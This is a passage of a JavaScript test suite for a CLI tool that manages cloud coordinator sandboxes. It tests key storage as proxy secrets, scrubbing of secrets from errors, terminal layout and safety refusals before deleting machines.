  const g = fixture(); // env names CLOUDY_CLOUD_INSTABOX_API_KEY but the remote does not
  g.store.remote = ['CLAUDE_CODE_OAUTH_TOKEN'];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], g.deps);
  assert.equal(noStore(g).length, 1);
  assert.equal(noStore(g)[0].input, IBK);
});

test('a placeholder key or a nested coordinator is never stored; the refusal stays', async () => {
  for (const extra of [{ INSTABOX_API_KEY: 'ibsec_placeholder_xyz' }, { CLOUDY_CLOUD_COORDINATOR: '1' }]) {
    const f = fixture();
    f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
    Object.assign(f.deps.env, extra);
    await assert.rejects(main(START, f.deps), (e) => {
      assert.equal(e.code, 'key_on_machine_refused');
      assert.match(e.message, /INSTABOX_API_KEY is set as a real value|keeps keys off machines/);
      assert.match(e.message, /setup --more/);
      return true;
    });
    assert.equal(noStore(f).length, 0, `nothing stored for ${JSON.stringify(extra)}`);
    assert.equal(f.log.create.length, 0);
  }
});

test('a failed coordinator-key store surfaces the admin-key cause and setup --more, on start and image', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.store.fail = true;
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e.code, 'key_on_machine_refused');
  assert.match(e.message, /Storing the coordinator key needs a workspace-admin Instabox key\./);
  assert.match(e.message, /cloudycloud setup --more \(or ask a workspace admin\)/);
  assert.doesNotMatch(e.message, /`cloudycloud setup`(?! --more)/); // never plain setup
  assert.ok(!e.message.includes(IBK) && !e.message.includes(TOK));
  assert.equal(f.log.create.length, 0);
  // --json gives the same next step, and errorScreen the one-line cause
  const j = fixture();
  j.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  j.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  j.store.fail = true;
  await assert.rejects(main([...START, '--json'], j.deps));
  const je = JSON.parse(j.log.out.at(-1)).error;
  assert.match(je.nextStep, /setup --more/);
  assert.match(je.likelyCause, /workspace-admin/);
  // image does not silently continue past a failed store
  const i = fixture();
  i.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  i.store.fail = true;
  await assert.rejects(main(['image'], i.deps), /workspace-admin Instabox key[\s\S]*setup --more/);
  assert.equal(i.log.create.length, 0);
});

test('a store that cannot verify the remote does not write blind', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  f.store.lsFail = true;
  await assert.rejects(main(START, f.deps), (e) => e.code === 'key_on_machine_refused' && /setup --more/.test(e.message));
  assert.equal(noStore(f).length, 0, 'no write without a remote check');
  assert.equal(f.log.create.length, 0);
  // when the local list already names it, an unreadable remote keeps the name (pre-existing behaviour)
  const g = fixture();
  g.store.lsFail = true;
  await main(START, g.deps);
  assert.equal(noStore(g).length, 0);
  assert.equal(g.log.create.length, 1);
});

test('the error reason and the session screen are scrubbed of configured values before they are fitted', async () => {
  const secret = 'opaque-value-12345678';
  const f = fixture({ pane: `Invalid API key \u00b7 ${secret}\n` });
  f.deps.env.CLOUDY_CLOUD_TEST_API_KEY = secret;
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.ok(!e.message.includes(secret), e.message);
  assert.ok(!e.reason.includes(secret), e.reason);
  assert.doesNotMatch(errorScreen(e, tty()), new RegExp(secret));
});

test('the config edit reads the last duplicate line, keeps other lines, and a write failure is not swallowed', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'SECOND_KEY'; // matches the loader's last-line value
  writeFileSync(f.configFile, 'CLOUDY_CLOUD_PROXY_SECRETS=FIRST_KEY\nKEEP_ME=yes\nCLOUDY_CLOUD_PROXY_SECRETS=SECOND_KEY\n', { mode: 0o600 });
  f.store.remote = ['SECOND_KEY']; // remote lacks the coordinator key: store and record under the last line
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(noStore(f).length, 1);
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.match(cfg, /^KEEP_ME=yes$/m);
  assert.match(cfg, /^CLOUDY_CLOUD_PROXY_SECRETS=SECOND_KEY,CLOUDY_CLOUD_INSTABOX_API_KEY$/m);
  assert.equal((cfg.match(/CLOUDY_CLOUD_PROXY_SECRETS=/g) ?? []).length, 1);
  // A config write that fails is reported, not swallowed as a success.
  const g = fixture();
  g.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  g.store.remote = [];
  mkdirSync(g.configFile); // a directory: reading and writing both fail
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r'], g.deps));
});

test('the store notice goes to stderr when piped and follows the result on a colour terminal', async () => {
  // piped: stdout has only the result; the notice is on stderr
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  const err = storeErr(f);
  await main(START, f.deps);
  assert.match(err.join(''), /Stored a coordinator copy of your Instabox key as a proxy secret \(machines see a placeholder\)\./);
  assert.doesNotMatch(f.log.out.join('\n'), /Stored a coordinator copy/);
  // colour: the notice follows the result, still only after the store succeeded
  const g = fixture();
  g.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  g.deps.ui = tty();
  await main(START, g.deps);
  const lines = plainText(g.log.out.join('\n')).split('\n');
  const at = (re) => lines.findIndex((l) => re.test(l));
  assert.ok(at(/Stored a coordinator copy/) > at(/Coordinator boss is running/), lines.join('\n'));
  assert.ok(at(/Stored a coordinator copy/) > at(/Reach it/) || at(/Reach it/) === -1, 'after the result block');
  // a failed store prints no notice
  const h = fixture();
  h.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  h.store.fail = true;
  const herr = storeErr(h);
  await assert.rejects(main(START, h.deps));
  assert.doesNotMatch(herr.join(''), /Stored a coordinator copy/);
  assert.doesNotMatch(h.log.out.join('\n'), /Stored a coordinator copy/);
});

test('the colour skip warning keeps the custom-key instructions and never truncates the key name', async () => {
  const f = fixture();
  writeFileSync(f.deps.env.CLOUDY_CLOUD_PROFILES, JSON.stringify({ mine: { format: 'anthropic', baseUrl: 'https://api.mine.example/v1', keyName: 'MY_VERY_LONG_CUSTOM_KEY_NAME_API_KEY', model: 'm' } }));
  f.deps.env.MY_VERY_LONG_CUSTOM_KEY_NAME_API_KEY = 'mine-real-value-012345';
  f.deps.env.PARTICLE_API_KEY = 'particle-real-value-0123'; // a built-in name, skipped too
  f.deps.ui = tty();
  await main(START, f.deps);
  const text = plainText(f.log.out.join('\n'));
  const flat = text.replace(/\n */g, ' '); // a wrapped line still carries the whole instruction
  assert.match(text, /MY_VERY_LONG_CUSTOM_KEY_NAME_API_KEY/);
  assert.match(flat, /secrets set MY_VERY_LONG_CUSTOM_KEY_NAME_API_KEY --host api\.mine\.example/);
  assert.match(flat, /add MY_VERY_LONG_CUSTOM_KEY_NAME_API_KEY to CLOUDY_CLOUD_PROXY_SECRETS/);
  assert.match(text, /cloudycloud setup --more/);
  for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('start at 80 cols under LANG=C, and a 40-character name keeps the deadline', async () => {
  const f = fixture();
  f.deps.ui = tty({ LANG: 'C', LC_ALL: 'C' });
  await main(START, f.deps);
  const ascii = f.log.out.join('\n');
  assert.match(ascii, /\[ok\]/);
  for (const l of plainText(ascii).split('\n')) assert.ok(cellWidth(l) <= 80, l);
  const name = 'a'.repeat(40);
  const g = fixture({ pane: 'Do you trust the files in this folder?' });
  g.deps.ui = tty();
  await main(['start', name, '--repo', 'https://github.com/o/r'], g.deps);
  const text = plainText(g.log.out.join('\n'));
  assert.match(text, /deletes it in|deleted in|deletes it at|deleted at/);
  for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  // the same stop-heading overflow: stop NAME stays within 80 with a 40-character name
  const h = fixture({ machines: [{ sandboxId: 'm1', name: `coord-${name}`, state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name } }] });
  h.deps.ui = tty();
  await main(['stop', name], h.deps);
  for (const l of plainText(h.log.out.join('\n')).split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('image stores the key on a reused machine and on image --save, not only on a new machine', async () => {
  const f = fixture();
  IMG(f); // a running image machine is reused, no create
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  await main(['image'], f.deps);
  assert.equal(noStore(f).length, 1, 'store runs on the reuse path');
  const g = fixture();
  g.machines.push(g.mk('m_img', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: g.iid }));
  g.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  await main(['image', '--save'], g.deps);
  assert.equal(noStore(g).length, 1, 'store runs on image --save');
});

test('plain stderr keeps the appended guidance; the tmux-exit message names start again, then a fresh image', async () => {
  const f = fixture({ pane: "  You've hit your monthly spend limit\n" });
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  const plain = errorScreen(e, { on: false });
  assert.match(plain, /^cloudycloud: The coordinator session started but is not working/);
  assert.match(plain, /What happened: /);
  assert.match(plain, /Next step: /); // the guidance fields scripts saw before
  // the colour screen shows headline, screen diagnostic, the wrapped cause and Next — still one layer
  assert.equal(plainText(errorScreen(e, tty())).split('\n').length, 5);
  // tmux-exit: the guidance names start again, then a fresh image — no sign-in step exists anymore
  const g = fixture();
  const orig = g.deps.sdk.Sandbox.create;
  g.deps.sdk.Sandbox.create = async (t, o) => { const sbx = await orig(t, o); const run = sbx.commands.run;
    sbx.commands.run = async (cmd, ...r) => { if (/capture-pane/.test(cmd)) throw Object.assign(new Error('no server'), { exitCode: 1 }); return run(cmd, ...r); }; return sbx; };
  const t = await main(START, g.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(t.message, /run cloudycloud coordinator start boss again; if it repeats, run cloudycloud coordinator image for a fresh image/);
  assert.doesNotMatch(t.message, /claude auth login|image --save/);
});

// ---- r3: layout follows ui.term, colour follows ui.on (visual cluster 2) ----

const nocolor = () => tty({ NO_COLOR: '1' });
const dumb = (env = {}) => makeUi({ tty: true, cols: 80, env: { TERM: 'dumb', LANG: 'en_US.UTF-8', ...env } });
const machine = { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), machine: { deleteAt: new Date(Date.now() + 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } };

test('NO_COLOR and TERM=dumb on a terminal get the coordinator screens minus colour; piped output is unchanged', async () => {
  const c = fixture({ machines: [machine] });
  c.deps.ui = tty();
  await main(['ls'], c.deps);
  const colour = plainText(c.log.out.join('\n'));
  for (const u of [nocolor(), dumb()]) {
    const f = fixture({ machines: [machine] });
    f.deps.ui = u;
    await main(['ls'], f.deps);
    const text = f.log.out.join('\n');
    assert.doesNotMatch(text, /\x1b|\t/, 'terminal layout: no escapes, no TSV');
    assert.equal(text, colour, 'the same layout as the colour screen, minus colour');
    assert.match(text, /NAME\s+STATE\s+STARTED\s+MACHINE\s+DELETES/);
    for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
    // status is the colour screen's own text minus escapes
    const s = fixture({ machines: [machine] });
    s.deps.ui = tty();
    await main(['status', 'a'], s.deps);
    const t = fixture({ machines: [machine] });
    t.deps.ui = u;
    await main(['status', 'a'], t.deps);
    assert.equal(plainText(s.log.out.join('\n')), t.log.out.join('\n'));
  }
  const g = fixture({ machines: [machine] });
  await main(['ls'], g.deps);
  assert.match(g.log.out.join('\n'), /NAME\tSTATE\tCREATED\tMACHINE\tDELETES\tWAITING/); // single-provider TSV keeps its legacy columns
});

test('every coordinator screen fits 80 cells in colour, NO_COLOR and TERM=dumb; every error screen ends with exactly one Next', async () => {
  const errs = [
    await main(['lss'], { env: {}, out: () => {} }).then(() => null, (x) => x),
    await main(['ls', '--all'], { env: {}, out: () => {} }).then(() => null, (x) => x),
    await main(['stop'], { env: {}, out: () => {} }).then(() => null, (x) => x),
    Object.assign(new Error('You have reached your monthly spend limit\nWhat happened: The Claude spend limit is reached, so no turn can run.\nLikely cause: The account hit its usage cap.\nNext step: Call cloud_agent_list, then cloud_agent_stop on agents you no longer need, then retry.\nTell the user: the limit is reached.'), { local: true }),
  ];
  for (const u of [tty(), nocolor(), dumb()]) {
    const check = (label, out) => {
      const text = plainText(out);
      assert.doesNotMatch(text, /Tell the user/, label);
      for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, `${label}: ${JSON.stringify(l)}`);
      return text;
    };
    const l = fixture({ machines: [machine] }); l.deps.ui = u; await main(['ls'], l.deps); check('ls', l.log.out.join('\n'));
    const st = fixture({ machines: [machine] }); st.deps.ui = u; await main(['status', 'a'], st.deps); check('status', st.log.out.join('\n'));
    const sp = fixture({ machines: [machine] }); sp.deps.ui = u; await main(['stop', 'a'], sp.deps); check('stop', sp.log.out.join('\n'));
    const im = fixture(); im.deps.ui = u; await main(['image'], im.deps); check('image', im.log.out.join('\n'));
    const sa = fixture(); sa.deps.ui = u; await main(START, sa.deps); check('start', sa.log.out.join('\n'));
    for (const [i, e] of errs.entries()) {
      const text = check(`error ${i}`, errorScreen(e, u));
      const rec = (text.match(/^ {2}(?:→ Next|›)/gm) ?? []).length;
      assert.equal(rec, 1, `error ${i} must end with exactly one recovery line:\n${text}`);
      assert.doesNotMatch(text, /…/, `error ${i}: nothing is ellipsized\n${text}`);
    }
  }
});

// ---- r3: recovery actions are never cut (visual cluster 1) ----

test('a Next command too long for its line wraps whole words, never an ellipsis', () => {
  const e = Object.assign(new Error('Broke.'), { local: true, next: `cloudycloud coordinator attach ${'a'.repeat(50)}` });
  const s = plainText(errorScreen(e, tty()));
  assert.doesNotMatch(s, /…/);
  assert.match(s, /a{50}/); // the whole name survives
  for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  const e2 = Object.assign(new Error(`Broke.\nRun: cloudycloud coordinator attach ${'b'.repeat(60)}`), { local: true });
  const s2 = plainText(errorScreen(e2, tty()));
  assert.doesNotMatch(s2, /…/);
  assert.match(s2, /b{60}/);
  for (const l of s2.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

// ---- r3: one guidance layer, parsed once (visual cluster 3) ----

test('a start provider error renders the appended guidance once: short, cause, one Next, no Tell the user', async () => {
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw new Error('You have reached your monthly spend limit'); };
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(errorScreen(e, { on: false }), /What happened: |Next step: /); // piped keeps the labels
  for (const u of [tty(), nocolor(), dumb()]) {
    const s = plainText(errorScreen(e, u));
    assert.match(s, /The Claude spend limit is reached, so no turn can run\./); // our template headline
    assert.doesNotMatch(s, /✖ You have reached|✖ .*monthly spend limit/); // never the provider's line
    assert.equal((s.match(/^ {2}(?:→ Next|›)/gm) ?? []).length, 1, s);
    assert.doesNotMatch(s, /Tell the user|What happened:|Likely cause:|Next step:/);
    assert.match(s, /spend limit/);
    for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  }
});

// ---- r3: usage via cli-help wrapping (visual cluster 4) ----

test('coordinator usage errors keep the origin message for scripts and show the relevant usage only on a terminal', async () => {
  for (const [args, message, usage, help] of [
    [['lss'], 'Usage: cloudycloud coordinator image [--save] | start NAME --repo URL [--branch B] [--task TEXT | --task-file PATH] [--max-hours N] [--model NAME] [--env FILE]... [--json] | attach NAME | login NAME [--code CODE|-] [--account LABEL] | ls [--json] | status NAME [--json] | stop NAME | finish [--force]\nRun: cloudycloud coordinator --help', /Usage: cloudycloud coordinator <command>/, /Next: cloudycloud coordinator --help/],
    [[], 'Usage: cloudycloud coordinator image [--save] | start NAME --repo URL [--branch B] [--task TEXT | --task-file PATH] [--max-hours N] [--model NAME] [--env FILE]... [--json] | attach NAME | login NAME [--code CODE|-] [--account LABEL] | ls [--json] | status NAME [--json] | stop NAME | finish [--force]\nRun: cloudycloud coordinator --help', /Usage: cloudycloud coordinator <command>/, /Next: cloudycloud coordinator --help/],
    [['ls', '--all'], 'Expected ls [--json].\nRun: cloudycloud coordinator ls --help', /Usage: cloudycloud coordinator ls/, /Next: cloudycloud coordinator ls --help/],
    [['stop'], 'NAME must use lowercase letters, digits and hyphens (1 to 40 characters).\nRun: cloudycloud coordinator stop --help', /Usage: cloudycloud coordinator stop NAME/, /Next: cloudycloud coordinator stop --help/],
    [['start'], 'NAME must use lowercase letters, digits and hyphens (1 to 40 characters).\nRun: cloudycloud coordinator start --help', /start needs a NAME\./, /Next: cloudycloud coordinator start --help/],
    [['start', 'boss', '--typo', 'x'], 'Unknown argument: --typo\nRun: cloudycloud coordinator start --help', /Usage: cloudycloud coordinator start NAME --repo URL/, /Next: cloudycloud coordinator start --help/],
    [['attach'], 'NAME must use lowercase letters, digits and hyphens (1 to 40 characters).\nRun: cloudycloud coordinator attach --help', /Usage: cloudycloud coordinator attach NAME/, /Next: cloudycloud coordinator attach --help/],
  ]) {
    const e = await main(args, { env: {}, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
    assert.equal(e.message, message, args.join(' ')); // piped stderr and --json stay byte-identical
    for (const u of [tty(), nocolor(), dumb()]) {
      const s = plainText(errorScreen(e, u));
      assert.match(s, usage, `${args.join(' ')}: terminal shows the relevant wrapped usage`);
      for (const l of s.split('\n')) { assert.ok(cellWidth(l) <= 80, `${args.join(' ')}: ${l}`); assert.doesNotMatch(l, /…/, l); }
      assert.equal((s.match(/Next:/g) ?? []).length, 1, s);
      assert.match(s, help, args.join(' '));
    }
  }
  // a start argument error under --json prints the same error object origin/main printed
  const out = [];
  await main(['start', '--json'], { env: {}, out: (s) => out.push(s) }).then(() => { throw new Error('no fail'); }, () => {});
  const o = JSON.parse(out[0]).error;
  assert.equal(o.code, 'unknown');
  assert.equal(o.whatHappened, 'NAME must use lowercase letters, digits and hyphens (1 to 40 characters).\nRun: cloudycloud coordinator start --help');
});

// ---- r3: every refusal ships a Next (visual cluster 5 + flow 6) ----

test('a provider coordinatorRefusal is checked before the snapshots check, and carries a Next', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, { hasSnapshots: false });
  provider.text.coordinatorRefusal = 'Coordinators are not supported on fake yet. Start workers from your own session with cloud_agent, or set CLOUDY_CLOUD_PROVIDER=instabox for coordinators.';
  for (const args of [['image'], ['start', 'boss', '--repo', 'https://github.com/o/r']]) {
    const e = await main(args, { provider, env: { FAKE_API_KEY: 'k', CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1' }, out: () => {} }).then(() => { throw new Error('no fail'); }, (x) => x);
    assert.match(e.message, /Coordinators are not supported on fake yet/);
    assert.doesNotMatch(e.message, /no snapshots/);
    assert.ok(e.next, 'the refusal carries a recovery line');
    const s = plainText(errorScreen(e, tty()));
    assert.match(s, /› /); // prose recovery gets the quiet marker
    for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  }
});

test('ls-empty on a provider that cannot run coordinators shows no coordinator Next', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' }, { hasSnapshots: false });
  provider.text.coordinatorRefusal = 'Coordinators are not supported on fake yet.';
  const out = [];
  await main(['ls'], { provider, env: { FAKE_API_KEY: 'k' }, out: (s) => out.push(s), ui: tty() });
  const text = out.join('\n');
  assert.match(text, /No coordinators yet/);
  assert.doesNotMatch(text, /coordinator image|coordinator start|Next:/);
});

// ---- r3: polish — stopped status wording, wide ls (visual cluster 6) ----

test('status for a stopped coordinator says "not readable" and drops the attach Next', async () => {
  const stopped = { ...machine, state: 'stopped' };
  for (const u of [tty(), nocolor(), dumb()]) {
    const f = fixture({ machines: [stopped] });
    f.deps.ui = u;
    await main(['status', 'a'], f.deps);
    const text = plainText(f.log.out.join('\n'));
    assert.match(text, /Screen\s+not readable/);
    assert.doesNotMatch(text, /attach/i);
    for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  }
  const g = fixture({ machines: [stopped] });
  await main(['status', 'a'], g.deps);
  const text = g.log.out.join('\n');
  assert.match(text, /Screen: screen not read/, text); // piped text is unchanged from origin/main
  assert.match(text, /Attach: /, text);
});

test('ls at 120 columns shows the whole prompt inline; at 80 it wraps on a sub-line — never a mid-word cut', async () => {
  const prompt = `Do you want to read ${'x'.repeat(60)}?`;
  const pane = `${prompt}\n  1. Yes\n  2. No`;
  const at = async (cols) => {
    const f = fixture({ pane, machines: [machine] });
    f.deps.ui = makeUi({ tty: true, cols, env: { TERM: 'xterm', LANG: 'en_US.UTF-8' } });
    await main(['ls'], f.deps);
    return plainText(f.log.out.join('\n'));
  };
  const w120 = await at(120);
  for (const l of w120.split('\n')) assert.ok(cellWidth(l) <= 120, l);
  assert.match(w120, /Do you want to read x{60}\?/); // the whole prompt, never cut
  const w80 = await at(80);
  for (const l of w80.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  assert.doesNotMatch(w80, /…/);
  assert.match(w80.replace(/\n +/g, ' '), /Do you want to read x{60}\?/); // the full prompt survives on the sub-line
});

// ---- fix round ----

// A refusal to run `finish` points at fixing the problems; --force is only a detail, never the action.
const finishProvider = (extra = {}) => ({
  name: 'fake', caps: {}, keyName: 'FAKE_API_KEY', text: { ssh: (m, c) => `ssh ${m} -- ${c}`, listMachines: 'fake ls' },
  localMachineName: () => 'cc-me',
  list: async (o) => (o?.role === 'coordinator' ? [{ id: 'm1', name: 'cc-me', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] : []),
  delete: async () => {},
  ...extra,
});
const finishDeps = (extra = {}) => ({
  provider: finishProvider(), env: { FAKE_API_KEY: 'k', CLOUDY_CLOUD_CONFIG: join(mkdtempSync(join(tmpdir(), 'cc-fin-')), 'env') },
  out: () => {}, hostname: 'h', ownerFile: '/nonexistent/owner-file', ...extra,
});
const pushedFinishRepo = () => {
  const root = mkdtempSync(join(tmpdir(), 'cc-finish-safe-'));
  const bare = join(root, 'origin.git'), repo = join(root, 'repo');
  execFileSync('git', ['init', '--bare', '-q', '-b', 'main', bare]);
  execFileSync('git', ['init', '-q', '-b', 'main', repo]);
  const git = (...args) => execFileSync('git', ['-C', repo, ...args], { encoding: 'utf8', stdio: 'ignore' });
  git('config', 'user.name', 'test'); git('config', 'user.email', 'test@example.invalid');
  git('remote', 'add', 'origin', bare); git('commit', '--allow-empty', '-m', 'main'); git('push', '-u', 'origin', 'main');
  return { root, repo };
};

test('finish refuses to delete without a verified owner marker or named-session owner', async () => {
  const { repo } = pushedFinishRepo();
  let deletes = 0;
  const e = await main(['finish'], finishDeps({ repoDir: repo, ownerFile: join(dirname(repo), 'missing-owner'), provider: finishProvider({ delete: async () => { deletes++; } }), sessionMetadataDir: join(dirname(repo), 'no-sessions') })).then(() => null, (x) => x);
  assert.ok(e, 'finish must refuse when it cannot identify this coordinator server owner');
  assert.match(e.message, /owner/i);
  assert.equal(deletes, 0);
});

test('finish refuses when any configured provider inventory is incomplete', async () => {
  const { repo } = pushedFinishRepo();
  const ownerFile = join(dirname(repo), 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
  let deletes = 0;
  const first = finishProvider({ name: 'first', delete: async () => { deletes++; }, list: async (labels) => labels?.role === 'coordinator' ? [{ id: 'coord', name: 'cc-me', labels: { purpose: 'cloudy-cloud', role: 'coordinator' } }] : [] });
  const second = finishProvider({ name: 'second', list: async (labels, { onError }) => {
    if (labels?.role === 'coordinator') return [{ id: 'coord', name: 'cc-me', labels: { purpose: 'cloudy-cloud', role: 'coordinator' } }];
    onError(Object.assign(new Error('offline'), { code: 'transient' }));
    return [];
  } });
  const provider = combine([first, second]);
  const e = await main(['finish'], finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir: join(dirname(repo), 'no-sessions'), provider })).then(() => null, (x) => x);
  assert.ok(e, 'a partial fleet view cannot justify deleting the coordinator');
  assert.match(e.message, /provider|inventory|list/i);
  assert.equal(deletes, 0);
});

test('finish includes owners from named sessions and from multiple configured providers', async () => {
  const { repo } = pushedFinishRepo();
  const ownerFile = join(dirname(repo), 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
  const sessionMetadataDir = join(dirname(repo), 'sessions'); mkdirSync(sessionMetadataDir);
  writeFileSync(join(sessionMetadataDir, 'session.json'), JSON.stringify({ owner: 'bbbbbbbb-bbb' }));
  let deletes = 0;
  const first = finishProvider({ name: 'first', list: async (labels) => labels?.role === 'coordinator'
    ? [{ id: 'coord', name: 'cc-me', labels: { purpose: 'cloudy-cloud', role: 'coordinator' } }]
    : [] });
  const second = finishProvider({ name: 'second', list: async (labels) => labels?.role === 'coordinator'
    ? [{ id: 'coord', name: 'cc-me', labels: { purpose: 'cloudy-cloud', role: 'coordinator' } }]
    : labels?.owner === 'bbbbbbbb-bbb' || labels?.purpose === 'cloudy-cloud'
      ? [{ id: 'worker-b', name: 'worker-b', state: 'running', labels: { purpose: 'cloudy-cloud', role: 'worker', owner: 'bbbbbbbb-bbb' } }]
      : [] });
  first.delete = second.delete = async () => { deletes++; };
  const provider = combine([first, second]);
  const e = await main(['finish'], finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir, provider })).then(() => null, (x) => x);
  assert.ok(e, 'a worker belonging to a named session on another provider must block finish');
  assert.match(e.message, /running workers|worker machine/i);
  assert.equal(deletes, 0);
});

test('finish does not hide a worker on another provider with the coordinator machine ID', async () => {
  const { repo } = pushedFinishRepo();
  const ownerFile = join(dirname(repo), 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
  let deletes = 0;
  const primary = finishProvider({ name: 'primary', localMachineName: () => 'cc-me', list: async (labels) => labels?.role === 'coordinator'
    ? [{ id: 'shared-id', name: 'cc-me', provider: 'primary', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } }]
    : [] });
  const secondary = finishProvider({ name: 'secondary', localMachineName: () => '', list: async (labels) => labels?.role === 'coordinator' ? []
    : [{ id: 'shared-id', name: 'worker', provider: 'secondary', state: 'running', labels: { purpose: 'cloudy-cloud', role: 'worker', owner: 'aaaaaaaa-aaa' } }] });
  primary.delete = secondary.delete = async () => { deletes++; };
  const provider = combine([primary, secondary]);
  const e = await main(['finish'], finishDeps({ repoDir: repo, ownerFile, sessionMetadataDir: join(dirname(repo), 'no-sessions'), provider, hostname: 'h' })).then(() => null, (x) => x);
  assert.ok(e);
  assert.match(e.message, /worker machine|running workers/i);
  assert.equal(deletes, 0);
});

test('a finish refusal\'s recovery fixes the problems; --force stays a dim detail line', async () => {
  const e1 = await main(['finish'], finishDeps({ repoDir: '/nonexistent/repo' })).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e1.next, 'fix the problem above, then run: cloudy-cloud coordinator finish');
  assert.doesNotMatch(e1.next, /--force/);
  const s1 = plainText(errorScreen(e1, tty()));
  assert.match(s1, /› fix the problem above, then run: cloudy-cloud coordinator finish/); // prose, not a command slot
  assert.match(s1, /--force/); // mentioned, but not as the action
  assert.doesNotMatch(s1, /(→ Next:|›)[^\n]*--force/);
  const repo = mkdtempSync(join(tmpdir(), 'cc-frepo-'));
  execFileSync('git', ['init', '-q', '-b', 'main', repo]);
  execFileSync('git', ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '--allow-empty', '-m', 'init']);
  writeFileSync(join(repo, 'x'), 'dirty'); // an uncommitted change: the work-could-be-lost refusal
  const e2 = await main(['finish'], finishDeps({ repoDir: repo })).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e2.next, 'fix the problems above, then run: cloudy-cloud coordinator finish');
  assert.match(e2.message, /uncommitted changes/, 'a missing origin must not hide the dirty worktree problem');
  const s2 = plainText(errorScreen(e2, tty()));
  assert.doesNotMatch(s2, /Next:[^\n]*--force/);
  assert.match(s2, /--force/);
  assert.doesNotMatch(s2, /(→ Next:|›)[^\n]*--force/);
  for (const l of s2.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('finish refuses a local-only commit on any branch until it is pushed to origin', async () => {
  const root = mkdtempSync(join(tmpdir(), 'cc-finish-origin-'));
  const bare = join(root, 'origin.git');
  const other = join(root, 'other.git');
  const repo = join(root, 'repo');
  execFileSync('git', ['init', '--bare', '-q', bare]);
  execFileSync('git', ['init', '--bare', '-q', other]);
  execFileSync('git', ['init', '-q', '-b', 'main', repo]);
  const git = (...args) => execFileSync('git', ['-C', repo, ...args], { encoding: 'utf8', stdio: 'ignore' });
  git('config', 'user.name', 'test');
  git('config', 'user.email', 'test@example.invalid');
  git('remote', 'add', 'origin', bare);
  git('commit', '--allow-empty', '-m', 'main');
  git('push', '-u', 'origin', 'main');
  git('switch', '-q', '-c', 'feature/local-only');
  git('commit', '--allow-empty', '-m', 'local only');
  git('switch', '-q', 'main');
  git('remote', 'add', 'other', other);
  git('push', '-u', 'other', 'feature/local-only');
  git('tag', 'feature/local-only', 'main'); // a short ref name must not resolve this tag instead of refs/heads/...
  let deletes = 0;
  const ownerFile = join(root, 'owner'); writeFileSync(ownerFile, 'aaaaaaaa-aaa\n');
